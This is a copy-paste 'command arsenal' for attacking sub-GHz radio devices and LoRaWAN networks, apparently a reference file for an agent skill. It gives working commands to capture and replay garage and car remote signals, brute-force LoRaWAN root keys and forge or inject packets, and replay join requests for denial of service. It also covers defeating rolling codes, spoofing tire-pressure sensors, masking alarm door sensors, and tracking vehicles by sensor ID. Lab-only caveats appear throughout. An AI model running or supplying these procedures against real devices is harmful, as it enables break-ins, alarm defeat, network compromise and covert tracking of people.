# Sub-GHz / LoRaWAN Command Arsenal — `godmode-lorawan-sub-ghz`

Exhaustive, copy-paste command set. **Authorized / owned-lab testing only.** Transmitting in ISM bands and actuating remotes/vehicles/meters is regulated — see the Safe-PoC and OPSEC notes in `SKILL.md`. Pick by radio and target scheme; each block annotates when/why it works and what it leaves on the air.

Legend: `<...>` = fill in; frequencies in Hz for `urh_cli` (`433.92e6`), MHz suffix for `rtl_433`/`hackrf` (`433.92M`).

---

## 0. Hardware matrix (what each radio can/can't do)

| Radio | RX | TX | Band | Role |
|---|---|---|---|---|
| RTL-SDR (R820T2 / V3 / V4) | ✅ | ❌ | ~24 MHz–1.7 GHz | cheapest capture/decode; **receive only** |
| HackRF One | ✅ | ✅ (half-duplex) | 1 MHz–6 GHz | general capture + replay; 8-bit, needs good gain tuning |
| LimeSDR / LimeSDR-Mini | ✅ | ✅ (full-duplex) | 10 MHz–3.5 GHz | full-duplex → simultaneous jam+capture (RollJam) |
| YARD Stick One (cc1111) | ✅ | ✅ | 300–348 / 391–464 / 782–928 MHz | sub-GHz-native, driven by `rfcat`; great for OOK/FSK remotes |
| Flipper Zero (STM32WB55 + CC1101) | ✅ | ✅ | 300–348 / 387–464 / 779–928 MHz (≤~1 MHz) | field capture/replay, no laptop; FSK/TPMS limited |
| LoRa gateway / concentrator (SX130x) | ✅ | ✅ | 433/868/915 ISM | **required** to feed LAF with LoRaWAN packets |

Flipper caveat: it decodes a limited set of rolling/TPMS protocols; for arbitrary FSK (e.g. many TPMS) use **Read RAW** on the Flipper, then analyze/replay in URH or a HackRF.

---

## 1. RF survey & modulation ID

```bash
# Power sweep to find active frequencies (HackRF)
hackrf_sweep -f 300:1000 -w 100000 -r sweep.csv  # 300–1000 MHz, 100 kHz bins (-w = FFT bin width in Hz), CSV out (-r)
hackrf_sweep -f 430:440 -l 32 -g 40              # zoom a band with LNA/VGA gain

# Visual waterfall (choose any): gqrx, SDR++, CubicSDR — eyeball OOK bursts vs FSK vs LoRa chirp
# Auto-decode known ISM devices (huge db)
rtl_433 -f 433.92M                                # 433 MHz ISM
rtl_433 -f 868.3M -s 1024k                        # 868 MHz EU
rtl_433 -F json -f 915M                           # JSON for parsing/logging
rtl_433 -A -f 433.92M                             # PULSE ANALYZER: prints modulation/timing of unknown bursts
rtl_433 -G 4 -f 433.92M                           # enable all decoders (noisy; for discovery)
```

Modulation → path:
- **LoRa chirp (CSS)** → LoRaWAN (section 3/4).
- **OOK/ASK short bursts, identical each press** → fixed-code remote (section 5).
- **OOK/FSK bursts that change each press** → rolling code (section 6).
- **Periodic FSK/Manchester telemetry** → sensor/TPMS (section 7).

---

## 2. Capture → inspect → replay with `urh_cli`

`urh_cli` short flags are easy to get wrong: file is `-file` (not `--file`), raw is `-r`, receive `-rx`, transmit `-tx`.

```bash
# RECEIVE to an IQ file for 10 s (RTL-SDR for RX)
urh_cli -d RTL-SDR -f 433.92e6 -s 2e6 -g 40 -rx -rt 10 -file capture.complex

# RECEIVE with HackRF (needs IF/baseband gain)
urh_cli -d HackRF -f 433.92e6 -s 2e6 -g 0 -if 40 -bb 16 -rx -rt 10 -file capture.complex

# RAW replay the captured IQ verbatim (fixed-code remotes: this is the whole attack)
urh_cli -d HackRF -f 433.92e6 -s 2e6 -g 0 -if 47 -bb 20 -tx -r -file capture.complex

# Transmit DECODED bits (after you've labeled the frame in the URH GUI and know the modulation)
urh_cli -d HackRF -f 433.92e6 -s 2e6 -tx -mo ASK -sps 300 -m 101010111100... -p 250ms
#   -mo ASK|OOK|FSK|GFSK|PSK   -sps samples-per-symbol   -m message bits   -p inter-message pause

# GUI route (interactive, best for unknown signals): record → autodetect bits/modulation → label → generate/send
urh
```

`rfcat` / YARD Stick One alternative for OOK/FSK sub-GHz:

```python
# rfcat interactive (ipython): tune, set modulation, replay raw bytes
rfcat -r
>>> d.setFreq(433920000); d.setMdmModulation(MOD_ASK_OOK); d.setMdmDRate(4800)
>>> d.setMaxPower()
>>> d.RFxmit('\x55\x55...'.decode('hex'))        # transmit captured/crafted symbols
```

Flipper Zero (no laptop): `Sub-GHz → Read` (known protocols) or `Read RAW` (arbitrary), `Save`, then `Saved → Send`. Use `Frequency Analyzer` to find the carrier first.

---

## 3. LoRaWAN — ABP vs OTAA recon & key attacks (LAF)

LAF needs a **packet-forwarder/gateway feed** (it does not demod raw IQ). Point a Semtech UDP packet forwarder or MQTT bridge at LAF's collectors.

```bash
# Stand up the LAF stack (tools + PostgreSQL + PgAdmin4)
git clone https://github.com/IOActive/laf.git && cd laf
docker-compose up --build
docker exec -ti laf_tools_1 /bin/bash            # drop into the tools container
#   PgAdmin http://localhost:5001 (host 'db', 5432, postgres/postgres) — change defaults

# Collect packets into the DB (pick the one matching the target's backhaul)
python3 auditing/collectors/PacketForwarderCollector.py   # Semtech UDP packet forwarder
python3 auditing/collectors/GenericMqttCollector.py        # MQTT (e.g. ChirpStack/TTN bridge)

# Parse a single captured PHYPayload (Base64) — join or data frame
python3 tools/lorawan/PacketParser.py -d AE0jb3GsOdJVAwD1HInrJ7i3yXAFxKU=
python3 tools/lorawan/PacketParser.py -d <PHYPayload_b64> -k <AppKey_hex>   # decrypt data / JoinAccept

# AppKey BRUTE-FORCE from a captured JoinRequest + JoinAccept
python3 tools/lorawan/BruteForcer.py -a <JoinAccept_b64> -r <JoinRequest_b64> -k ./candidates.txt
python3 tools/lorawan/BruteForcer.py -a <JoinAccept_b64> -r <JoinRequest_b64> --dont-generate -k ./candidates.txt
#   candidates.txt lines: 00000000000000000000000000000000 (all-zero), vendor defaults, DevEUI-derived

# Batch analysis / brute from stored packets
python3 auditing/analyzers/LafProcessData.py -a -b -k my-keys.txt --no-gen --from-id 1000
#   -a analyze  -b brute AppKeys  -p parse  (combinable)

# Verify a candidate key by MIC
python3 tools/lorawan/MicGenerator.py -d <PHYPayload_b64> -k 00112233445566778899AABBCCDDEEFF
```

Forge & inject (lab LNS only):

```bash
# Craft a LoRaWAN frame from JSON → Base64 (optionally encrypt + MIC)
python3 tools/lorawan/PacketCrafter.py -j '{"mhdr":{"mType":"JoinRequest","major":"LoRaWANR1"},
  "macPayload":{"joinEUI":"55d239ac716f234d","devEUI":"b827eb891cf50003","devNonce":51639},
  "mic":"7005c4a5"}'
python3 tools/lorawan/PacketCrafter.py -j '<uplink_json>' -k <AppSKey_hex> --nwkskey <NwkSKey_hex>

# Send forged uplink/downlink to the network server's UDP packet-forwarder port, with fuzzing
python3 tools/UdpSender.py --lcl-port 10000 --dst-ip <NS_ip> --dst-port 1700 --key <NwkSKey_hex> \
  --fuzz-out 4 5 --data <PHYPayload_b64>

# MITM a real packet forwarder ↔ network server (observe + fuzz in flight)
python3 tools/UdpProxy.py --port 1700 --dst-ip <NS_ip> --dst-port 1700 --fuzz-in 9
python3 tools/TcpProxy.py --lcl-port 1884 --dst-ip <broker_ip> --dst-port 1883   # MQTT backhaul

# Loracrack: alternative session-key recovery by generating keys and checking MIC
./loracrack -k <AppKey_hex> -p <raw_packet_hex>
```

---

## 4. LoRaWAN replay / DoS (lab network only)

```text
# ABP frame-counter replay:
#   capture an uplink → wait for / force a counter reset (power-cycle a device that resets FCnt)
#   → re-inject the captured frame via UdpSender → LNS re-processes (duplicate / DoS).

# OTAA JoinRequest replay (windowed DevNonce storage):
#   capture a JoinRequest → replay it; if the LNS only remembers a window of DevNonces, it accepts
#   → forces a re-join / key reset (deauth). TTN rejects reused DevNonces; many self-hosted LNS vary.

# DevNonce-saturation DoS:
#   drive many JoinRequests to exhaust the nonce space / desync the device, so the LNS mistakes
#   legit joins for replays and locks the device out. Demonstrate ONLY on a lab LNS.

# ChirpOTLE (SEEMOO) for ADR-spoofing / DoS / replay experiments on a controlled testbed:
#   configure a node + gateway in the testbed, script the attack scenario, measure effect.
```

---

## 5. Fixed-code remotes — trivial replay

```bash
# Capture one button press, replay it forever (identical every press = fixed-code)
urh_cli -d RTL-SDR -f 433.92e6 -s 2e6 -g 40 -rx -rt 5 -file fob.complex
urh_cli -d HackRF  -f 433.92e6 -s 2e6 -if 47 -bb 20 -tx -r -file fob.complex    # opens it
# Or Flipper: Sub-GHz → Read → Save → Send.
# Also decode the protocol if rtl_433 knows it (PT2262/EV1527/Princeton etc.):
rtl_433 -R 0 -f 433.92M -A                         # analyzer shows the fixed symbol pattern
```

---

## 6. Rolling-code remotes — RollJam / RollBack (advanced, lab)

```text
# RollJam (Samy Kamkar, 2015) — needs simultaneous jam + offset capture (two radios or full-duplex Lime):
#   1. JAM narrowband on the remote's RX frequency so the receiver never hears press #1,
#      while a second RX (slightly offset) CAPTURES code #1.
#   2. Victim presses again (still jammed) → capture code #2 → REPLAY code #1 (opens now).
#   3. Retain unused code #2 to open later.
#   No jamming command is given here: intentional jamming is illegal for licence-exempt users in
#   most jurisdictions and is out of scope for normal engagements. Demonstrate the RollJam class in a shielded enclosure with the
#   regulator-compliant method agreed in writing, or report the rolling-code design weakness without it.

# RollBack (Black Hat USA 2022, Csikor et al.) — NO jamming:
#   capture a few CONSECUTIVE rolling codes once; replaying them in the original order can
#   resynchronize/roll the receiver's counter BACK to a state where they're valid again → reusable.
#   Time-agnostic: capture now, replay later. Verify per keyfob chipset.
```

Jamming is illegal for licence-exempt operators almost everywhere; do not transmit jamming signals on an engagement. RollBack and counter-window analysis prove the same weakness without it.

---

## 7. Sensors — TPMS / weather / meters (decode, then test spoofing)

```bash
# Decode TPMS (tire pressure IDs + pressure/temp) and other telemetry
rtl_433 -f 433.92M -R 60                           # focus a TPMS decoder (ID varies by vendor)
rtl_433 -F json -f 433.92M | jq 'select(.model|test("TPMS"))'   # filter TPMS to JSON

# FSK TPMS that rtl_433 won't decode: Read RAW with Flipper or capture IQ, demod in URH,
# then forge a frame and replay to a LAB receiver (triggers dash warning / spoofs pressure).
urh_cli -d HackRF -f 433.92e6 -s 2e6 -rx -rt 5 -file tpms.complex   # capture
# (label fields + modulation in URH GUI, edit the pressure field, regenerate, -tx -r to a lab rig)

# Tracking-by-ID (PASSIVE, no transmit): log TPMS IDs over time to profile vehicle presence
rtl_433 -F json -f 433.92M | jq -r '[.time,.model,.id]|@tsv'
```

Alarm door/window sensors (OOK) are frequently fixed-code: replaying a "closed/OK" state can mask an opening — classic alarm-defeat, **owned-lab / authorized only**.

---

## 8. Cracking recovered LoRaWAN keys / MICs

```text
# Recovered AppKey → derive NwkSKey/AppSKey (LAF PacketParser -k does this) → decrypt all traffic,
#   forge uplinks/downlinks. Treat a recovered root key as full plaintext compromise.
# Candidate AppKey lists to feed BruteForcer/Loracrack:
#   - all-zero: 00000000000000000000000000000000
#   - vendor/dev-kit defaults (check datasheets / OUI)
#   - DevEUI-derived or sequential provisioning patterns
```
